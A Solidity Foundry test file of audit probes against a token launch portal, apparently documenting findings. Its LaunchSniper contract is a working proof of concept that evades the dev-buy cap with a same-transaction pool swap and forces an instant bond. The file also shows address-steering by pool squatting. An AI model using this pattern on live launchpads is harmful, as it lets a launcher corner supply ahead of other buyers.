// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {Math} from "@openzeppelin/contracts/utils/math/Math.sol";
import {ReentrancyGuard} from "@openzeppelin/contracts/utils/ReentrancyGuard.sol";

import {ArgusDividendTracker} from "../../src/ArgusDividendTracker.sol";
import {ArgusFeeLocker} from "../../src/ArgusFeeLocker.sol";
import {ArgusPortal, LaunchParams, TokenMeta} from "../../src/ArgusPortal.sol";
import {ArgusTaxProcessor} from "../../src/ArgusTaxProcessor.sol";
import {ArgusTaxToken} from "../../src/ArgusTaxToken.sol";
import {
    INonfungiblePositionManager,
    IUniswapV3Factory,
    IUniswapV3Pool
} from "../../src/interfaces/IUniswapV3.sol";
import {ArgusUnits} from "../../src/libraries/ArgusUnits.sol";
import {TickMath} from "../../src/libraries/TickMath.sol";
import {ArgusConstants, TaxConfig} from "../../src/types/ArgusTypes.sol";

import {MockFactory, MockNPM, MockNativeUsdc, MockPool} from "./ArgusPortal.t.sol";

/// @notice A launcher that is a CONTRACT rather than an EOA.
///
/// @dev The whole finding is that this is allowed. `ArgusPortal.launch` is
///      `nonReentrant`, so nothing here re-enters it - the extra buy and the
///      bond happen AFTER `launch` returns, in the same transaction, which the
///      guard does not and cannot cover.
contract LaunchSniper {
    ArgusPortal public portal;
    address public pool;
    address public token;

    receive() external payable {}

    function run(
        ArgusPortal portal_,
        LaunchParams calldata p,
        TokenMeta calldata meta,
        bytes32 salt,
        uint256 devBuyNative18,
        uint256 extraUsdc6,
        bool alsoBond
    ) external returns (address launched) {
        portal = portal_;

        // 1. A dev buy at or under `devBuyMaxBps`. Passes the cap check.
        launched = portal_.launch{value: devBuyNative18}(p, meta, salt);
        token = launched;

        (,, int24 tickBond, bool tokenIsToken0,, address pool_,,,,) = portal_.launches(launched);
        pool = pool_;

        // 2. The same buy again, straight at the pool, with no cap, no tick
        //    bound and no competition. Still the launch transaction.
        if (extraUsdc6 != 0) {
            bool zeroForOne = !tokenIsToken0;
            uint160 limit = zeroForOne ? TickMath.MIN_SQRT_RATIO + 1 : TickMath.MAX_SQRT_RATIO - 1;
            // forge-lint: disable-next-line(unsafe-typecast)
            IUniswapV3Pool(pool_).swap(address(this), zeroForOne, int256(extraUsdc6), limit, "");
        }

        // 3. Latch the milestone the same transaction created.
        if (alsoBond) portal_.bond(launched);

        tickBond; // silence unused
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        require(msg.sender == pool, "not our pool");
        int256 owed = amount0Delta > 0 ? amount0Delta : amount1Delta;
        require(owed > 0, "nothing owed");
        // forge-lint: disable-next-line(unsafe-typecast)
        IERC20(ArgusUnits.USDC).transfer(msg.sender, uint256(owed));
    }
}

/// @title Adversarial probes on ArgusPortal.launch and the curve.
///
/// @dev Read-only with respect to `src/`. Every test here documents a property
///      the contracts DO have; two of them document a property a comment in
///      `src/ArgusPortal.sol` claims and the code does not deliver.
contract ArgusPortalLaunchAttackTest is Test {
    uint256 private constant SUPPLY = 1_000_000_000e18;
    uint256 private constant START_FDV = 2_500e6; // $2,500
    uint256 private constant BOND_FDV = 69_000e6; // $69,000

    /// @dev The same 2% the repo's own unit suite deploys with.
    uint16 private constant DEV_BUY_MAX_BPS = 200;

    address private constant TREASURY = address(0x7EA5);

    ArgusPortal private portal;
    MockFactory private factory;
    MockNPM private npm;

    address private tokenImpl;
    address private processorImpl;
    address private trackerImpl;
    address private lockerImpl;

    function setUp() public {
        vm.etch(ArgusUnits.USDC, address(new MockNativeUsdc()).code);
        vm.allowCheatcodes(ArgusUnits.USDC);
        vm.label(ArgusUnits.USDC, "ArcUSDC");

        tokenImpl = address(new ArgusTaxToken());
        processorImpl = address(new ArgusTaxProcessor());
        trackerImpl = address(new ArgusDividendTracker());
        lockerImpl = address(new ArgusFeeLocker());

        factory = new MockFactory();
        npm = new MockNPM(factory);

        portal = _portalWithCap(DEV_BUY_MAX_BPS);
    }

    function _portalWithCap(uint16 capBps) private returns (ArgusPortal) {
        return new ArgusPortal(
            IUniswapV3Factory(address(factory)),
            INonfungiblePositionManager(address(npm)),
            tokenImpl,
            processorImpl,
            trackerImpl,
            lockerImpl,
            TREASURY,
            100,
            5_000,
            capBps
        );
    }

    // ------------------------------------------------------------- helpers --

    function _cfg(uint16 buyTaxBps, uint16 sellTaxBps, address creatorWallet)
        private
        pure
        returns (TaxConfig memory)
    {
        return TaxConfig({
            buyTaxBps: buyTaxBps,
            sellTaxBps: sellTaxBps,
            creatorBps: 6_000,
            burnBps: 4_000,
            dividendBps: 0,
            creatorWallet: creatorWallet,
            taxDuration: 0,
            minimumShareBalance: 0
        });
    }

    function _params(uint256 supply, uint256 startFdv, uint256 bondFdv, TaxConfig memory cfg)
        private
        pure
        returns (LaunchParams memory)
    {
        return LaunchParams({
            name: "Argus Test",
            symbol: "ARKT",
            totalSupply: supply,
            startFdvUsdc6: startFdv,
            bondFdvUsdc6: bondFdv,
            tax: cfg
        });
    }

    function _meta() private pure returns (TokenMeta memory) {
        return TokenMeta({imageURI: "", website: "", twitter: "", telegram: ""});
    }

    function _saltFor(ArgusPortal p, address creator, bool wantTokenIsToken0) private view returns (bytes32) {
        for (uint256 i; i < 4_000; ++i) {
            bytes32 s = bytes32(i);
            address predicted = p.predictToken(creator, s);
            if ((uint160(predicted) < uint160(ArgusUnits.USDC)) == wantTokenIsToken0) return s;
        }
        revert("no salt found for that ordering");
    }

    /*//////////////////////////////////////////////////////////////
        FINDING: devBuyMaxBps is void inside the launch transaction
    //////////////////////////////////////////////////////////////*/

    /// @dev `src/ArgusPortal.sol:646-664` justifies the cap with: "The dev buy is
    ///      not that: it executes inside the launch transaction, at the opening
    ///      tick, with no market to compete against. Uncapped, a creator takes
    ///      ~30% of supply for a few hundred dollars before a single other buyer
    ///      can exist."
    ///
    ///      A contract launcher reproduces every one of those conditions with a
    ///      second `pool.swap` after `launch` returns. Same transaction, same
    ///      opening tick, still no other buyer.
    function test_Attack_DevBuyCapIsVoidInsideTheLaunchTransaction() public {
        _assertCapBypassed(true);
        _assertCapBypassed(false);
    }

    function _assertCapBypassed(bool tokenIsToken0) private {
        LaunchSniper sniper = new LaunchSniper();
        bytes32 salt = _saltFor(portal, address(sniper), tokenIsToken0);

        // buyTaxBps == 0 is legal: `ArgusTaxToken.initialize` only rejects
        // buy + sell == 0 (`src/ArgusTaxToken.sol:176`). So the follow-up buy is
        // untaxed too, and the only cost on the way in is the pool's own 1%
        // fee. The exit is NOT measured here: `MockPool.swap` refuses to sell
        // the launched token, so the round-trip economics are out of scope for
        // this file.
        LaunchParams memory p = _params(SUPPLY, START_FDV, BOND_FDV, _cfg(0, 1_000, address(sniper)));

        uint256 devBuy = 40e18; // ~1.6% of supply: comfortably under the 2% cap
        uint256 extra = 500e6; // $500 straight at the pool

        vm.deal(address(sniper), devBuy + ArgusUnits.toNative18(extra));
        address token = sniper.run(portal, p, _meta(), salt, devBuy, extra, false);

        uint256 held = IERC20(token).balanceOf(address(sniper));
        uint256 capTokens = (SUPPLY * DEV_BUY_MAX_BPS) / ArgusConstants.BPS;

        emit log_named_uint("supply bps held by the launcher", (held * ArgusConstants.BPS) / SUPPLY);
        emit log_named_uint("devBuyMaxBps", DEV_BUY_MAX_BPS);

        assertGt(held, capTokens * 5, "the launcher did not clear five times the cap");
        assertGt((held * ArgusConstants.BPS) / SUPPLY, 1_500, "expected well over 15% of supply for $540");
    }

    /// @dev The same bypass, sized to the sentence the comment actually makes:
    ///      "~30% of supply for a few hundred dollars".
    function test_Attack_ThirtyPercentOfSupplyForUnderAThousandDollars() public {
        // buyTaxBps == 0, the config a launcher who wants this would choose.
        assertGt(_bpsOfSupplyBoughtFor(1_100e6, 0), 3_000, "under 30% of supply, untaxed");
        // And with the suite's own 5% buy tax, which the launcher pays to
        // themselves and the treasury rather than to the market.
        assertGt(_bpsOfSupplyBoughtFor(1_100e6, 500), 2_800, "under 28% of supply, taxed");
    }

    function _bpsOfSupplyBoughtFor(uint256 extraUsdc6, uint16 buyTaxBps) private returns (uint256 bps) {
        LaunchSniper sniper = new LaunchSniper();
        bytes32 salt = _saltFor(portal, address(sniper), true);
        LaunchParams memory p = _params(SUPPLY, START_FDV, BOND_FDV, _cfg(buyTaxBps, 1_000, address(sniper)));

        vm.deal(address(sniper), ArgusUnits.toNative18(extraUsdc6));
        address token = sniper.run(portal, p, _meta(), salt, 0, extraUsdc6, false);

        bps = (IERC20(token).balanceOf(address(sniper)) * ArgusConstants.BPS) / SUPPLY;
        emit log_named_uint("buyTaxBps                ", buyTaxBps);
        emit log_named_uint("usdc6 spent              ", extraUsdc6);
        emit log_named_uint("supply bps held afterward", bps);
    }

    /*//////////////////////////////////////////////////////////////
        FINDING: bond() latches in the launch transaction at ANY bondFdv
    //////////////////////////////////////////////////////////////*/

    /// @dev AUDIT-MAINNET finding 10 says the launch-block bond is "reachable
    ///      only with a tight bond target ... The lifecycle fork test uses
    ///      $2,500 -> $69,000 and 2%, where the fraction needed is 81% and the
    ///      cap binds first, so the suite never sees it."
    ///
    ///      The cap only binds on the Portal's own swap. With the follow-up
    ///      swap there is no tight-target condition at all: this launches at the
    ///      repo's own $2,500 -> $69,000 and bonds in the creating transaction.
    function test_Attack_BondsInItsOwnLaunchTransactionAtTheRepoSpreadFdv() public {
        _assertBondsInLaunchTx(true);
        _assertBondsInLaunchTx(false);
    }

    function _assertBondsInLaunchTx(bool tokenIsToken0) private {
        LaunchSniper sniper = new LaunchSniper();
        bytes32 salt = _saltFor(portal, address(sniper), tokenIsToken0);
        LaunchParams memory p = _params(SUPPLY, START_FDV, BOND_FDV, _cfg(0, 1_000, address(sniper)));

        uint256 devBuy = 40e18;
        uint256 extra = 12_000e6; // $12,000 carries $2,500 FDV past $69,000

        vm.deal(address(sniper), devBuy + ArgusUnits.toNative18(extra));
        address token = sniper.run(portal, p, _meta(), salt, devBuy, extra, true);

        (,,,, bool bonded,,,,,) = portal.launches(token);
        assertTrue(bonded, "the launch did not bond in its own transaction");
        assertEq(portal.curveProgressBps(token), ArgusConstants.BPS, "progress not complete");
    }

    /// @dev And the latch never unsets, so the price does not have to stay
    ///      there. Modelled by pushing the mock pool's price back to the
    ///      opening tick after the bond; the unit mock cannot execute the sell
    ///      leg (`MockPool.swap` only sells the launched token), so this asserts
    ///      the LATCH property, not the sell economics.
    function test_Attack_BondFlagSurvivesThePriceGoingStraightBackDown() public {
        LaunchSniper sniper = new LaunchSniper();
        bytes32 salt = _saltFor(portal, address(sniper), true);
        LaunchParams memory p = _params(SUPPLY, START_FDV, BOND_FDV, _cfg(0, 1_000, address(sniper)));

        uint256 extra = 12_000e6;
        vm.deal(address(sniper), ArgusUnits.toNative18(extra));
        address token = sniper.run(portal, p, _meta(), salt, 0, extra, true);

        (, int24 tickStart,,, bool bonded, address pool,,,,) = portal.launches(token);
        assertTrue(bonded, "did not bond");

        MockPool(payable(pool)).setSqrtPriceX96(TickMath.getSqrtRatioAtTick(tickStart));
        (,,,, bool stillBonded,,,,,) = portal.launches(token);
        assertTrue(stillBonded, "the flag unlatched");
        assertEq(portal.curveProgressBps(token), ArgusConstants.BPS, "progress fell back once the price did");
    }

    /*//////////////////////////////////////////////////////////////
        SeedFailed: how big the burned residue can actually get
    //////////////////////////////////////////////////////////////*/

    /// @dev AUDIT-MAINNET finding 11 records that the guard tolerates
    ///      `supply / 1000` while its comment says "a few wei", and that no test
    ///      measures the residue. This measures it.
    ///
    ///      The residue is one liquidity unit's worth of the seeded side, so it
    ///      is about `sqrt(supply18 / fdvUsdc6)` wei in EITHER ordering, and the
    ///      ratio to supply is therefore `1 / sqrt(supply18 * fdvUsdc6)`.
    ///      Reaching the 0.1% tolerance needs `supply18 * fdvUsdc6 ~= 1e6`,
    ///      which is orders of magnitude below where the liquidity maths still
    ///      returns a non-zero `L` - so the guard fires on `liquidity == 0`
    ///      first and there is no parameter set that burns 0.1%.
    ///
    ///      MEASURED AGAINST `MockNPM`, not against Uniswap's real position
    ///      manager. The mock floors where the real `getAmount0Delta` /
    ///      `getAmount1Delta` round UP, so the real residue is at most this one.
    function test_SeedResidue_IsAboutSqrtSupplyOverFdv_NotAThousandthOfSupply() public {
        _assertResidueTiny(1_000_000_000e18, 2_500e6, true);
        _assertResidueTiny(1_000_000_000e18, 2_500e6, false);
        // Deep out on the tick range, both directions.
        _assertResidueTiny(1e30, 1e6, true);
        _assertResidueTiny(1e30, 1e6, false);
        _assertResidueTiny(1e18, 1_000_000e6, true);
        _assertResidueTiny(1e18, 1_000_000e6, false);
        // The smallest supply the guard still lets through.
        _assertResidueTiny(1e15, 1e6, true);
        _assertResidueTiny(1e15, 1e6, false);
    }

    function _assertResidueTiny(uint256 supply, uint256 startFdv, bool tokenIsToken0) private {
        address creator = address(uint160(0xA11CE) + uint160(supply % 977) + (tokenIsToken0 ? 1 : 2));
        bytes32 salt = _saltFor(portal, creator, tokenIsToken0);

        LaunchParams memory p = _params(supply, startFdv, startFdv * 20, _cfg(500, 500, creator));

        vm.prank(creator);
        address token = portal.launch(p, _meta(), salt);

        uint256 residue = IERC20(token).balanceOf(ArgusConstants.DEAD);
        uint256 predicted = Math.sqrt(supply / startFdv) + 2;

        emit log_named_uint("supply         ", supply);
        emit log_named_uint("startFdvUsdc6  ", startFdv);
        emit log_named_uint("residue burned ", residue);
        emit log_named_uint("sqrt(supply/fdv)", predicted);
        emit log_named_uint("tolerance      ", supply / 1000);

        assertLe(residue, predicted * 8, "residue is not the one-liquidity-unit figure");
        // The headline: not within four orders of magnitude of the tolerance.
        assertLt(residue * 10_000, supply / 1000, "residue got within 1/10000 of the tolerance");
    }

    /// @dev And the direction the tolerance actually fails in: shrink the
    ///      parameters until the residue COULD be a thousandth of supply, and
    ///      `SeedFailed` fires instead of anything being burned. (It is the
    ///      `tokenUsed` limb that fires here, not `liquidity == 0`; the point is
    ///      that the guard rejects the launch rather than admitting the burn.)
    function test_SeedResidue_TheToleranceIsUnreachableAtEveryScaleThatLaunches() public {
        address creator = address(0xBEEF);
        bytes32 salt = _saltFor(portal, creator, true);
        // supply * fdvUsdc6 == 4e6, the point at which sqrt(supply/fdv) would be
        // a thousandth of supply.
        LaunchParams memory p = _params(4, 1e6, 20e6, _cfg(500, 500, creator));

        vm.prank(creator);
        vm.expectRevert(ArgusPortal.SeedFailed.selector);
        portal.launch(p, _meta(), salt);
    }

    /*//////////////////////////////////////////////////////////////
        _grindSalt: a griefer can STEER, not only deny
    //////////////////////////////////////////////////////////////*/

    /// @dev Squatting a PREFIX of the candidate sequence does not merely cost
    ///      the launcher a retry: it selects which candidate the launch lands
    ///      on. Here two squats move the launch from candidate 0 to candidate 2,
    ///      an address the griefer picked.
    ///
    ///      No gain was constructed from that control - the only launch-visible
    ///      property of the address is `tokenIsToken0`, and both orderings are
    ///      handled. Recorded so the liveness framing in
    ///      `src/ArgusPortal.sol:803-813` is not read as "the address is random".
    function test_Grind_APrefixSquatterSelectsTheLaunchedAddress() public {
        address creator = address(0xCAFE);
        bytes32 userSalt = bytes32(uint256(7));

        uint256 seed = uint256(keccak256(abi.encode(creator, userSalt)));
        address[] memory candidates = new address[](3);
        for (uint256 i; i < 3; ++i) {
            candidates[i] = _predictAt(bytes32(seed + i));
        }
        assertEq(portal.predictToken(creator, userSalt), candidates[0], "grind did not start at 0");

        // The griefer creates the 1% pool on candidates 0 and 1 only.
        factory.createPool(candidates[0], ArgusUnits.USDC, 10_000);
        factory.createPool(candidates[1], ArgusUnits.USDC, 10_000);

        assertEq(
            portal.predictToken(creator, userSalt), candidates[2], "prefix squatting did not steer the launch"
        );

        LaunchParams memory p = _params(SUPPLY, START_FDV, BOND_FDV, _cfg(500, 500, creator));
        vm.prank(creator);
        address token = portal.launch(p, _meta(), userSalt);
        assertEq(token, candidates[2], "launch did not land on the griefer's chosen candidate");
    }

    function _predictAt(bytes32 salt) private view returns (address) {
        // Clones.predictDeterministicAddress, inlined so the test does not
        // depend on the Portal's own grind to enumerate candidates.
        bytes20 impl = bytes20(tokenImpl);
        bytes32 initCodeHash;
        assembly {
            let ptr := mload(0x40)
            mstore(ptr, 0x3d602d80600a3d3981f3363d3d373d3d3d363d73000000000000000000000000)
            mstore(add(ptr, 0x14), impl)
            mstore(add(ptr, 0x28), 0x5af43d82803e903d91602b57fd5bf30000000000000000000000000000000000)
            initCodeHash := keccak256(ptr, 0x37)
        }
        return address(
            uint160(uint256(keccak256(abi.encodePacked(bytes1(0xff), address(portal), salt, initCodeHash))))
        );
    }

    /*//////////////////////////////////////////////////////////////
        Windows that are NOT open, asserted rather than assumed
    //////////////////////////////////////////////////////////////*/

    /// @dev The refund at `src/ArgusPortal.sol:677` hands control to the launcher
    ///      while `launch`'s guard is still held. That window is strictly worse
    ///      for the attacker than waiting: `bond` shares the same
    ///      `ReentrancyGuard`, so it is blocked there and is only reachable once
    ///      `launch` has returned.
    function test_RefundCallback_CannotReachBondOrLaunch() public {
        RefundReenterer r = new RefundReenterer();
        bytes32 salt = _saltFor(portal, address(r), true);
        LaunchParams memory p = _params(SUPPLY, START_FDV, BOND_FDV, _cfg(500, 500, address(r)));

        // A sub-1e12 value buys nothing and is refunded whole, which is the
        // cheapest way to reach the callback.
        vm.deal(address(r), 1e11);
        address token = r.run(portal, p, _meta(), salt, 1e11);
        assertTrue(token != address(0), "launch did not complete");

        // Not `UnknownToken`: the guard fires before `bond` reads anything.
        assertEq(
            r.reentrantBondRevert(),
            ReentrancyGuard.ReentrancyGuardReentrantCall.selector,
            "bond() was reachable from inside the refund callback"
        );

        // And after the transaction, the same call reaches the body.
        vm.expectRevert(ArgusPortal.UnknownToken.selector);
        portal.bond(address(0xdead));
    }
}

/// @dev Re-enters the Portal from the refund `.call` at
///      `src/ArgusPortal.sol:677`, recording what came back rather than
///      reverting - a revert here would roll the record back with it.
contract RefundReenterer {
    ArgusPortal private _portal;
    bytes4 public reentrantBondRevert;

    function run(
        ArgusPortal portal_,
        LaunchParams calldata p,
        TokenMeta calldata meta,
        bytes32 salt,
        uint256 value
    ) external returns (address) {
        _portal = portal_;
        return portal_.launch{value: value}(p, meta, salt);
    }

    receive() external payable {
        if (address(_portal) == address(0)) return;
        (bool ok, bytes memory err) =
            address(_portal).call(abi.encodeWithSelector(ArgusPortal.bond.selector, address(0xdead)));
        require(!ok, "bond succeeded mid-launch");
        reentrantBondRevert = bytes4(err);
    }
}
